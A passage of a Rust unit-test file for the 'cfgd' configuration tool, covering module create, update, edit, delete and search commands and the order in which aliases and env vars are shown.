        // failure should surface as a warning line.
        let ghost = work.path().join("does-not-exist-registry");
        let ghost_url = cfgd_core::test_helpers::file_url(&ghost);
        write_cfgd_yaml_with_registry(work.path(), "myreg", &ghost_url);

        let cli = test_cli(work.path());
        let (printer, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_search(run, "anything"))
            .expect("search should succeed even when a registry fails");
        drop(printer);

        let out = cfgd_core::test_helpers::captured_text(&buf);
        assert!(
            out.contains("Failed to fetch source: myreg"),
            "failure should mention the registry name: {out}"
        );
        assert!(
            out.contains("No modules found matching your query"),
            "with all registries failing, the empty-result message should render: {out}"
        );
        assert!(
            out.lines().any(|row| row.contains("myreg: ")
                && row.contains("; git CLI exit code 128: ")
                && row.contains(" — ")),
            "the lines git wrote are one row of the Errors section: {out}"
        );
    }
}

// ─── cmd_module_create — interactive file + script loops ────────

#[test]
fn cmd_module_create_interactive_imports_file_and_script_with_empty_description() {
    // Covers the interactive sub-branches uncovered by the existing
    // interactive test: an EMPTY description (crud.rs maps "" → None),
    // the file loop's push arm (a real path is imported, then "" breaks),
    // and the post-apply loop's push arm (a command is captured, then ""
    // breaks). Asserts the persisted module.yaml carries the imported
    // file entry + script, and that the empty description yields no
    // description field.
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());

    // A real source file for the interactive "Add file" prompt to import.
    let src = tempfile::tempdir().unwrap();
    let src_file = src.path().join("hello.conf");
    std::fs::write(&src_file, b"hello = true\n").unwrap();

    let (printer, _buf) = cfgd_core::output::Printer::for_test_with_prompt_responses_at(
        vec![
            // 1. Description — empty → None
            cfgd_core::output::PromptAnswer::Text(String::new()),
            // 2. Dependencies — empty
            cfgd_core::output::PromptAnswer::Text(String::new()),
            // 3. Package loop — empty → break immediately
            cfgd_core::output::PromptAnswer::Text(String::new()),
            // 4. File loop iter 1 — import the real file
            cfgd_core::output::PromptAnswer::Text(src_file.display().to_string()),
            // 5. File loop iter 2 — empty → break
            cfgd_core::output::PromptAnswer::Text(String::new()),
            // 6. Post-apply loop iter 1 — capture a command
            cfgd_core::output::PromptAnswer::Text("echo provisioned".to_string()),
            // 7. Post-apply loop iter 2 — empty → break
            cfgd_core::output::PromptAnswer::Text(String::new()),
        ],
        cfgd_core::output::Verbosity::Normal,
    );

    let args = make_module_create_args("interactive-file-mod");
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
        .expect("interactive create should succeed");
    drop(printer);

    let (doc, _) = load_module_document(dir.path(), "interactive-file-mod").unwrap();
    // Empty description prompt must persist as None, not Some("").
    assert_eq!(
        doc.metadata.description, None,
        "empty interactive description must map to None"
    );
    // The imported file must be tracked with a files/<basename> source and
    // the basename must have been copied into the module's files/ dir.
    assert_eq!(doc.spec.files.len(), 1, "one file should be imported");
    assert_eq!(
        doc.spec.files[0].source, "files/hello.conf",
        "imported file must be referenced by its basename under files/"
    );
    assert!(
        dir.path()
            .join("modules/interactive-file-mod/files/hello.conf")
            .exists(),
        "the file must be physically copied into the module"
    );
    // The captured post-apply command must persist.
    let scripts = doc
        .spec
        .scripts
        .as_ref()
        .expect("a captured script must produce a scripts block");
    assert_eq!(scripts.post_apply.len(), 1);
    assert_eq!(scripts.post_apply[0].run_str(), "echo provisioned");
}

// ─── cmd_module_create — apply with non-empty plan, confirm declined ─

#[test]
#[serial_test::serial]
fn cmd_module_create_apply_declined_emits_applied_false_and_leaves_unapplied() {
    // Drives the `if args.apply` block with a NON-empty plan and the
    // confirmation prompt DECLINED. This exercises the plan-table render
    // + "N actions planned" + prompt_confirm(false) early-return arm
    // that emits {"applied": false} and returns before acquiring the
    // apply lock or mutating anything. An env-var spec gives the plan a
    // single action without needing any package manager.
    let dir = setup_config_dir();
    let _home = cfgd_core::with_test_home_guard(dir.path());

    let mut cli = test_cli(dir.path());
    // Pin state dir inside the temp home so no real state.db is touched.
    cli.state_dir = Some(dir.path().join("state"));

    let (printer, cap) = cfgd_core::output::Printer::for_test_doc_with_prompt_responses(vec![
        cfgd_core::output::PromptAnswer::Confirm(false),
    ]);

    let mut args = make_module_create_args("apply-declined-mod");
    args.apply = true;
    args.yes = false;
    args.env = vec!["CARGO_HOME_TEST=/tmp/x".to_string()];

    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
        .expect("create with apply declined should still succeed");
    drop(printer);

    // The emitted doc must record the decline as applied:false.
    let json = cap.json().expect("doc captured json");
    assert_eq!(json["name"], "apply-declined-mod");
    assert_eq!(
        json["applied"], false,
        "declining the apply prompt must report applied:false"
    );

    // The module.yaml is still written (create succeeded), but the env
    // var must NOT have been pushed into the live session: declining
    // returns before reconciler.apply runs. This asserts the module exists
    // on disk with the env entry recorded in its spec.
    let (doc, _) = load_module_document(dir.path(), "apply-declined-mod").unwrap();
    assert_eq!(doc.spec.env.len(), 1);
    assert_eq!(doc.spec.env[0].name, "CARGO_HOME_TEST");
}

// ─── cmd_module_update_local — remove file whose source is a directory ─

#[test]
fn cmd_module_update_remove_file_with_directory_source_recurses() {
    // Covers the `source_path.is_dir()` arm of the remove-file cleanup in
    // cmd_module_update_local: when the tracked file entry's
    // files/<source> is a DIRECTORY, removal must recurse
    // (remove_dir_all), not fail on remove_file. Asserts both the spec
    // entry is dropped AND the on-disk source directory is gone.
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "dirmod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: dirmod\nspec:\n  files:\n    - source: files/cfgdir\n      target: ~/.config/cfgdir\n",
    );
    // Materialize the directory source the entry references.
    let source_dir = dir.path().join("modules/dirmod/files/cfgdir");
    std::fs::create_dir_all(source_dir.join("nested")).unwrap();
    std::fs::write(source_dir.join("nested/a.conf"), b"x").unwrap();
    assert!(source_dir.is_dir());

    let cli = test_cli(dir.path());
    let printer = make_printer();
    let args = super::ModuleUpdateArgs {
        files: vec!["-~/.config/cfgdir".to_string()],
        ..make_module_update_args("dirmod")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "dirmod").unwrap();
    assert!(
        doc.spec.files.is_empty(),
        "the file entry must be removed from the spec"
    );
    assert!(
        !source_dir.exists(),
        "a directory source must be recursively removed from disk"
    );
}

// ─── cmd_module_update_local — remove nonexistent file warns, no change ─

#[test]
fn cmd_module_update_remove_missing_file_warns_and_reports_no_changes() {
    // The remove-files loop's else arm: a target not tracked by the
    // module warns "File '<t>' not found in module" and does NOT count as
    // a change. With no other edits, changes==0 so the handler emits the
    // "No changes specified" doc rather than rewriting module.yaml.
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "nofile",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: nofile\nspec:\n  packages: []\n",
    );

    let cli = test_cli_json(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();
    let args = super::ModuleUpdateArgs {
        files: vec!["-~/.config/never-tracked".to_string()],
        ..make_module_update_args("nofile")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert_eq!(json["name"], "nofile");
    assert_eq!(
        json["changes"], 0,
        "removing an untracked file is a no-op, not a change"
    );
}

// ─── cmd_module_update_local — remove one of two files keeps the other ─

#[test]
fn cmd_module_update_remove_one_file_retains_the_other() {
    // Exercises the retain-closure's keep arm: when removing one tracked
    // file, the non-matching entry must survive in the spec. Asserts the
    // surviving entry by target AND that the removed file's source on
    // disk is gone while the survivor's source remains.
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "twofiles",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: twofiles\nspec:\n  files:\n    - source: files/a.conf\n      target: ~/.config/a.conf\n    - source: files/b.conf\n      target: ~/.config/b.conf\n",
    );
    let files_dir = dir.path().join("modules/twofiles/files");
    std::fs::write(files_dir.join("a.conf"), b"a").unwrap();
    std::fs::write(files_dir.join("b.conf"), b"b").unwrap();

    let cli = test_cli(dir.path());
    let printer = make_printer();
    let args = super::ModuleUpdateArgs {
        files: vec!["-~/.config/a.conf".to_string()],
        ..make_module_update_args("twofiles")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let (doc, _) = load_module_document(dir.path(), "twofiles").unwrap();
    assert_eq!(doc.spec.files.len(), 1, "exactly one file should remain");
    assert_eq!(
        doc.spec.files[0].source, "files/b.conf",
        "the non-removed entry must survive the retain"
    );
    assert!(
        !files_dir.join("a.conf").exists(),
        "removed file's source must be deleted"
    );
    assert!(
        files_dir.join("b.conf").exists(),
        "retained file's source must remain"
    );
}

// ─── cmd_module_edit — re-open loop iterates then breaks ────────

#[test]
#[cfg(unix)]
#[serial_test::serial]
fn cmd_module_edit_reopens_on_confirm_then_breaks_on_decline() {
    // Covers the in-loop re-open arm of cmd_module_edit: when the file is
    // still invalid after the first edit, Confirm(true) re-opens the
    // editor (the loop body runs a second time), and the SECOND prompt
    // Confirm(false) breaks out — emitting "Saved with validation
    // errors" with valid:false. EDITOR=/usr/bin/true never fixes the
    // file, so parse_module Errs on every pass.
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "edit-reopen",
        "definitely not valid module yaml",
    );

    let cli = test_cli(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc_with_prompt_responses(vec![
        cfgd_core::output::PromptAnswer::Confirm(true),
        cfgd_core::output::PromptAnswer::Confirm(false),
    ]);

    let _editor = cfgd_core::test_helpers::EnvVarGuard::set("EDITOR", "/usr/bin/true");
    cmd_module_edit(&cli, &printer, "edit-reopen")
        .expect("edit must return Ok even after re-open then save-with-errors");
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert_eq!(json["name"], "edit-reopen");
    assert_eq!(
        json["valid"], false,
        "an unfixed module must report valid:false after the re-open loop"
    );
}

// ─── cmd_module_edit — not_found error path (crud.rs:640-652) ────

#[test]
fn cmd_module_edit_missing_module_returns_not_found_meta() {
    // No test exercised the `!module_yaml.exists()` gate at the top of
    // cmd_module_edit. Pin both the error kind and that the typed
    // ModuleError::NotFound survives the cli_error_ctx wrap so the exit
    // code resolves to NotFound (6) like every other named-resource miss.
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, _cap) = cfgd_core::output::Printer::for_test_doc();

    let err = cmd_module_edit(&cli, &printer, "ghost-edit")
        .expect_err("editing an absent module must be rejected");
    drop(printer);

    assert!(
        err.to_string().contains("not found"),
        "error must describe the miss: {err}"
    );
    let meta = err
        .downcast_ref::<crate::cli::CliErrorMeta>()
        .expect("handler returns CliErrorMeta");
    assert_eq!(meta.error_kind, "not_found");
    assert!(
        meta.extras["path"]
            .as_str()
            .is_some_and(|p| p.contains("ghost-edit")),
        "payload must carry the resolved module.yaml path: {:?}",
        meta.extras
    );
    // The typed CfgdError must remain downcastable through the wrap so
    // main.rs resolves the NotFound exit code.
    assert!(
        matches!(
            err.downcast_ref::<cfgd_core::errors::CfgdError>(),
            Some(cfgd_core::errors::CfgdError::Module(
                cfgd_core::errors::ModuleError::NotFound { .. }
            ))
        ),
        "inner typed ModuleError::NotFound must survive the cli_error_ctx wrap"
    );
}

// ─── cmd_module_edit — valid-manifest success Doc (crud.rs:663-692) ─

#[test]
#[cfg(unix)]
#[serial_test::serial]
fn cmd_module_edit_valid_manifest_emits_valid_true_doc() {
    // The edit-error tests cover the parse-Err loop; this drives the
    // happy branch: EDITOR=/usr/bin/true is a no-op editor, the on-disk
    // manifest is already valid, parse_module returns Ok on the first
    // pass, valid=true, and the success Doc is emitted (crud.rs:683-692).
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "edit-valid",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: edit-valid\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    let _editor = cfgd_core::test_helpers::EnvVarGuard::set("EDITOR", "/usr/bin/true");
    cmd_module_edit(&cli, &printer, "edit-valid").expect("editing a valid module must succeed");
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert_eq!(json["name"], "edit-valid");
    assert_eq!(
        json["valid"], true,
        "a valid manifest must report valid:true after the editor closes"
    );
    assert!(
        json["path"]
            .as_str()
            .is_some_and(|p| p.contains("edit-valid")),
        "success Doc must carry the module.yaml path: {json}"
    );
}

// ─── cmd_module_delete — ignore_not_found (crud.rs:724-726) ──────

#[test]
fn cmd_module_delete_ignore_not_found_emits_removed_false_doc() {
    // ignore_not_found=true against an absent module must NOT error — it
    // takes the emit_not_found_ignored arm at crud.rs:725-726, emitting a
    // success Doc with removed:false / reason:"not_found".
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "never-existed", true, false, true)
    })
    .expect("ignore_not_found must turn an absent-module delete into a no-op success");
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert_eq!(json["name"], "never-existed");
    assert_eq!(json["kind"], "module");
    assert_eq!(
        json["removed"], false,
        "nothing was removed for an absent module"
    );
    assert_eq!(json["reason"], "not_found");
}

// ─── cmd_module_delete — success Doc payload (crud.rs:844-854) ───

#[test]
fn cmd_module_delete_success_doc_payload_fields() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    // The success-path emit carries a structured record consumed by CI.
    // Pin every field on the wire: a clean delete of a no-files, no-lock
    // module reports filesProcessed:0, removedFromLockfile:false,
    // purge:false, cancelled:false.
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "del-doc",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: del-doc\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "del-doc", true, false, false)
    })
    .expect("clean delete should succeed");
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert_eq!(json["name"], "del-doc");
    assert_eq!(json["cancelled"], false);
    assert_eq!(json["filesProcessed"], 0);
    assert_eq!(json["removedFromLockfile"], false);
    assert_eq!(json["purge"], false);
    assert!(
        !dir.path().join("modules/del-doc").exists(),
        "module directory must be gone after a confirmed delete"
    );
}

#[test]
fn cmd_module_delete_purge_doc_payload_counts_processed_files() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    // Purge mode removes the deployed target file and reports the count.
    // Pin filesProcessed:1 + purge:true on the wire alongside the on-disk
    // effect, so the structured record stays coupled to the real action.
    let dir = setup_config_dir();
    let target_dir = tempfile::tempdir().unwrap();
    let target_file = target_dir.path().join("deployed.conf");
    std::fs::write(&target_file, "deployed").unwrap();
    let yaml = format!(
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: purge-doc\nspec:\n  files:\n    - source: files/deployed.conf\n      target: {}\n",
        cfgd_core::to_posix_string(&target_file)
    );
    make_module(dir.path(), "purge-doc", &yaml);
    std::fs::write(
        dir.path().join("modules/purge-doc/files/deployed.conf"),
        "deployed",
    )
    .unwrap();

    let cli = test_cli(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "purge-doc", true, true, false)
    })
    .expect("purge delete should succeed");
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert_eq!(json["purge"], true);
    assert_eq!(
        json["filesProcessed"], 1,
        "exactly one deployed file should be purged: {json}"
    );
    assert!(
        !target_file.exists(),
        "purge must remove the deployed target file"
    );
}

// ─── cmd_module_create — success Doc payload (crud.rs:324-328) ───

#[test]
fn cmd_module_create_success_doc_payload_fields() {
    // The non-apply create path emits a Doc with name/path/applied. Pin
    // applied:false (no --apply) and that the path points at the new
    // module dir, while asserting the on-disk module.yaml spec matches the
    // requested package set.
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    let args = super::ModuleCreateArgs {
        packages: vec!["ripgrep".to_string(), "fd".to_string()],
        ..make_module_create_args("create-doc")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &args))
        .expect("create should succeed");
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert_eq!(json["name"], "create-doc");
    assert_eq!(
        json["applied"], false,
        "create without --apply must report applied:false"
    );
    assert!(
        json["path"]
            .as_str()
            .is_some_and(|p| p.contains("create-doc")),
        "create Doc path must point at the new module dir: {json}"
    );

    let (doc, _) = load_module_document(dir.path(), "create-doc").unwrap();
    let names: Vec<&str> = doc.spec.packages.iter().map(|p| p.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["ripgrep", "fd"],
        "module.yaml must persist exactly the requested packages in order"
    );
}

// ─── cmd_module_update_local — success Doc payload (crud.rs:618-628) ─

#[test]
fn cmd_module_update_success_doc_payload_counts_changes() {
    // The mutating update path emits a Doc with name + an exact change
    // count. Two adds (one package, one env) → changes:2. Pin the count
    // and the resulting on-disk spec so the wire record stays coupled to
    // the real mutation.
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "upd-doc",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: upd-doc\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    let args = super::ModuleUpdateArgs {
        packages: vec!["ripgrep".to_string()],
        env: vec!["EDITOR=nvim".to_string()],
        ..make_module_update_args("upd-doc")
    };
    cmd_module_update_local(&cli, &printer, &args).expect("update should succeed");
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert_eq!(json["name"], "upd-doc");
    assert_eq!(
        json["changes"], 2,
        "one package add + one env add must report exactly 2 changes: {json}"
    );

    let (doc, _) = load_module_document(dir.path(), "upd-doc").unwrap();
    assert_eq!(doc.spec.packages.len(), 1);
    assert_eq!(doc.spec.packages[0].name, "ripgrep");
    assert_eq!(doc.spec.env.len(), 1);
    assert_eq!(doc.spec.env[0].name, "EDITOR");
    assert_eq!(doc.spec.env[0].value, "nvim");
}

#[test]
fn cmd_module_update_no_changes_doc_payload_reports_zero() {
    // The early-return "No changes specified" arm (crud.rs:605-614) emits
    // a Doc with changes:0. Pin the structured field, distinct from the
    // mutating path's count.
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "noop-doc",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: noop-doc\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, cap) = cfgd_core::output::Printer::for_test_doc();

    let args = make_module_update_args("noop-doc");
    cmd_module_update_local(&cli, &printer, &args).expect("no-op update should succeed");
    drop(printer);

    let json = cap.json().expect("doc captured json");
    assert_eq!(json["name"], "noop-doc");
    assert_eq!(
        json["changes"], 0,
        "an argument-free update must report changes:0: {json}"
    );
}

#[test]
fn cmd_module_update_remove_nonexistent_script_warns_not_found() {
    // Prior art (crud.rs:580-596): removing a script that isn't present —
    // even when no scripts block exists at all — warns "Script '<x>' not
    // found" rather than silently no-opping, matching env/alias removes.
    // changes stays 0, so the no-changes Doc is emitted.
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "noscript-doc",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: noscript-doc\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        post_apply: vec!["-echo absent".to_string()],
        ..make_module_update_args("noscript-doc")
    };
    cmd_module_update_local(&cli, &printer, &args)
        .expect("removing an absent script must warn, not error");
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Script 'echo absent' not found"),
        "must warn with the exact missing-script message: {output}"
    );
    assert!(
        output.contains("No changes specified"),
        "an unmatched script removal makes no change: {output}"
    );
}

// The "not found" message must echo the raw removal argument (flattened via
// `collapse_to_subject_line`, all lines preserved), not
// `condense_script_label`'s truncated first-line-only view — a condensed
// echo would hide the exact text that failed to match.
#[test]
fn cmd_module_update_remove_nonexistent_multiline_script_reports_raw_not_condensed() {
    let dir = tempfile::tempdir().unwrap();
    make_module(
        dir.path(),
        "noscript-multiline",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: noscript-multiline\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let args = super::ModuleUpdateArgs {
        post_apply: vec!["-line-one\nline-two".to_string()],
        ..make_module_update_args("noscript-multiline")
    };
    cmd_module_update_local(&cli, &printer, &args)
        .expect("removing an absent multi-line script must warn, not error");
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("line-two"),
        "not-found message must echo the full raw argument, got: {output}"
    );
    assert!(
        output.contains("line-one — line-two"),
        "raw argument must be joined via collapse_to_subject_line, not truncated to \
         just the first line, got: {output}"
    );
}

#[test]
fn cmd_module_update_preserves_leading_comment_block() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let printer = make_printer();

    // Real scaffolder — emits the schema modeline as the first line.
    let create_args = super::ModuleCreateArgs {
        description: Some("Comment keeper".to_string()),
        ..make_module_create_args("keeper")
    };
    crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_create(run, &create_args))
        .unwrap();
    let module_yaml = dir
        .path()
        .join("modules")
        .join("keeper")
        .join("module.yaml");

    // A user banner added by hand below the modeline.
    let raw = std::fs::read_to_string(&module_yaml).unwrap();
    let (modeline, body) = raw.split_once('\n').unwrap();
    let modeline = modeline.to_string();
    std::fs::write(&module_yaml, format!("{modeline}\n# team banner\n{body}")).unwrap();

    let args = super::ModuleUpdateArgs {
        env: vec!["EDITOR=nvim".to_string()],
        ..make_module_update_args("keeper")
    };
    cmd_module_update_local(&cli, &printer, &args).unwrap();

    let after = std::fs::read_to_string(&module_yaml).unwrap();
    let mut lines = after.lines();
    assert_eq!(
        lines.next().unwrap(),
        modeline,
        "modeline must survive the rewrite"
    );
    assert_eq!(
        lines.next().unwrap(),
        "# team banner",
        "user banner must survive the rewrite"
    );
    assert_eq!(after.matches("# team banner").count(), 1);
    let (doc, _) = load_module_document(dir.path(), "keeper").unwrap();
    assert_eq!(doc.spec.env[0].name, "EDITOR");
    assert_eq!(doc.spec.env[0].value, "nvim");
}

// -----------------------------------------------------------------------
// The shell pair's order across every surface that names both halves
// -----------------------------------------------------------------------

/// Aliases lead env vars on EVERY surface that names the pair — the per-module
/// dashboard's counts and its two itemized views, `cfgd module show`'s
/// sections, the pre-approval review a remote module is read on, and the
/// profile inventory `cfgd profile show` / `cfgd source show` / `cfgd source
/// add` all render. One surface listing them the other way makes a reader who
/// learned the order on one screen read the next one wrong, and the halves
/// carry no header of their own to say which is which.
///
/// `cfgd diff`'s `Shell` section is the one member whose order is a ROW order
/// rather than two blocks: its findings carry the kind they were recorded
/// under and no heading, so its arm asserts the ordering the section paints
/// with, over kinds the verifier itself supplies — the sort is lexical, and
/// `alias` preceding `env` there is otherwise an accident a rename would flip
/// in silence.
#[test]
fn every_surface_naming_the_shell_pair_lists_aliases_first() {
    let env = vec![cfgd_core::config::EnvVar {
        name: "EDITOR".into(),
        value: "nvim".into(),
        platforms: Vec::new(),
    }];
    let aliases = vec![cfgd_core::config::ShellAlias {
        name: "gs".into(),
        command: "git status".into(),
        platforms: Vec::new(),
    }];
    let spec = config::ModuleSpec {
        env: env.clone(),
        aliases: aliases.clone(),
        ..Default::default()
    };
    let declared = cfgd_core::modules::ModuleSurfaces::of(&spec);
    let module_status = crate::cli::status::ModuleStatus {
        packages_hash: None,
        files_hash: None,
        commit: None,
        integrity: None,
        name: "nvim".into(),
        packages: 0,
        files: 0,
        aliases: declared.aliases.len(),
        env: declared.env.len(),
        scripts: Vec::new(),
        declared,
        system: Vec::new(),
        depends: Vec::new(),
        status: cfgd_core::state::MODULE_STATUS_INSTALLED.into(),
        last_applied: None,
        scope: None,
        package_state: Vec::new(),
        deployed_files: Vec::new(),
        drift: Vec::new(),
        drift_checked_live: false,
        last_scan_at: None,
        scoped_scans: Default::default(),
        system_errors: Vec::new(),
        standing: Vec::new(),
    };
    let now = "2026-05-14T12:00:00Z";
    let mut surfaces: Vec<(&str, String)> = Vec::new();
    for (surface, view) in [
        (
            "cfgd status <module>",
            crate::cli::status::ModuleStatusView::Compact,
        ),
        (
            "cfgd status <module> -o wide",
            crate::cli::status::ModuleStatusView::Inventory {
                masking: crate::cli::EnvValueMasking::default(),
            },
        ),
        (
            "cfgd status <module> --show-values",
            crate::cli::status::ModuleStatusView::Inventory {
                masking: crate::cli::EnvValueMasking::revealing(),
            },
        ),
    ] {
        let (printer, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        printer.emit(crate::cli::status::build_module_status_doc(
            &module_status,
            view,
            now,
        ));
        drop(printer);
        surfaces.push((surface, cfgd_core::test_helpers::captured_text(&buf)));
    }

    let show = super::ModuleShowOutput {
        name: "nvim".into(),
        metadata: super::ModuleShowMetadata { version: None },
        directory: "/cfg/modules/nvim".into(),
        source: "local".into(),
        violation: None,
        depends: Vec::new(),
        spec: spec.clone(),
        resolved: None,
    };
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    printer.emit(super::list_show::build_module_show_doc(
        &show,
        None,
        crate::cli::InventoryDetail::default(),
        "->",
    ));
    drop(printer);
    surfaces.push((
        "cfgd module show",
        cfgd_core::test_helpers::captured_text(&buf),
    ));

    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    super::registry::print_module_review_summary(
        &printer,
        "nvim",
        &make_loaded_module("nvim", spec),
        "abc123",
        "sha256:def456",
    );
    drop(printer);
    surfaces.push((
        "cfgd module add (review)",
        cfgd_core::test_helpers::captured_text(&buf),
    ));

    let resolved_profile = cfgd_core::config::ResolvedProfile {
        layers: Vec::new(),
        merged: cfgd_core::config::MergedProfile {
            env: env.clone(),
            aliases: aliases.clone(),
            ..Default::default()
        },
    };
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    printer.emit(crate::cli::profile::show::build_profile_show_doc(
        &resolved_profile,
        "workstation",
        std::path::Path::new("/cfg/config.yaml"),
        &[],
        printer.arrow(),
        crate::cli::InventoryDetail::default(),
        true,
    ));
    drop(printer);
    surfaces.push((
        "cfgd profile show",
        cfgd_core::test_helpers::captured_text(&buf),
    ));

    for (surface, text) in surfaces {
        // The review names the env half `Environment`; every other surface
        // names it `Env`, and both open on the same four letters.
        let at = |needle: &str| {
            text.lines()
                .position(|l| l.trim_start().starts_with(needle))
                .unwrap_or_else(|| panic!("{surface} renders no {needle} row:\n{text}"))
        };
        assert!(
            at("Aliases") < at("Env"),
            "{surface} lists env vars ahead of aliases:\n{text}"
        );
    }

    // The findings are taken from the verifier itself, so the kinds under test
    // are whatever the recorder writes rather than two literals a rename would
    // leave behind, and the rows are located by the ITEM each names.
    let home = tempfile::tempdir().unwrap();
    // An env file the run left behind holding none of what is declared: the
    // whole-file check reports one `env` finding and the per-item check one for
    // each half, which is the shape the section renders. With no file at all
    // the per-item check has nothing to read and there are no item rows to order.
    std::fs::write(
        cfgd_core::reconciler::primary_env_file(home.path()),
        "# nothing declared\n",
    )
    .unwrap();
    let ordered = cfgd_core::with_test_home(home.path(), || {
        crate::cli::diff::env_drift_ordered(
            cfgd_core::reconciler::env_verify_results(
                &cfgd_core::reconciler::LayeredEnv::from_parts("profile:test", &env, &aliases, &[]),
                cfgd_core::config::EnvScope::default(),
                &[],
            )
            .unwrap(),
        )
    });
    let row_of = |item: &str| {
        ordered
            .iter()
            .position(|r| r.resource_id == item)
            .unwrap_or_else(|| panic!("cfgd diff reports no drift for {item}: {ordered:#?}"))
    };
    assert!(
        row_of("gs") < row_of("EDITOR"),
        "cfgd diff's Shell section lists env vars ahead of aliases: {ordered:#?}"
    );
}

/// `module show --resolved` states which manager each declared package lands
/// on, and the three answers a resolution can give reach three different rows.
///
/// The rows were captured from hand-built `PackageDisplay` values, so the
/// resolution itself — the only host-reading part of the verb — was proven by
/// nothing: a manager map that stopped being consulted, or a platform gate
/// that stopped filtering, would have rendered the same golden.
#[test]
fn module_show_resolved_rows_states_each_of_the_three_resolutions() {
    use cfgd_core::providers::PackageManager;
    use cfgd_core::test_helpers::MockPackageManager;

    let apt = MockPackageManager::new("apt")
        .with_installed_at("ripgrep", "14.0.0")
        .offering("ripgrep", "14.1.0");
    let mgr_map: std::collections::HashMap<String, &dyn PackageManager> =
        [("apt".to_string(), &apt as &dyn PackageManager)]
            .into_iter()
            .collect();
    let platform = cfgd_core::platform::Platform {
        os: cfgd_core::platform::Os::Linux,
        distro: cfgd_core::platform::Distro::Debian,
        version: "12".to_string(),
        arch: cfgd_core::platform::Arch::X86_64,
    };

    let mut gated = make_pkg("mas-cli");
    gated.platforms = vec!["darwin".to_string()];
    // The entry the golden and the reference page both show, so the bytes
    // asserted below are the bytes those two pages promise.
    let mut unsatisfiable = make_pkg("obscure-tool");
    unsatisfiable.prefer = vec!["nix".to_string()];
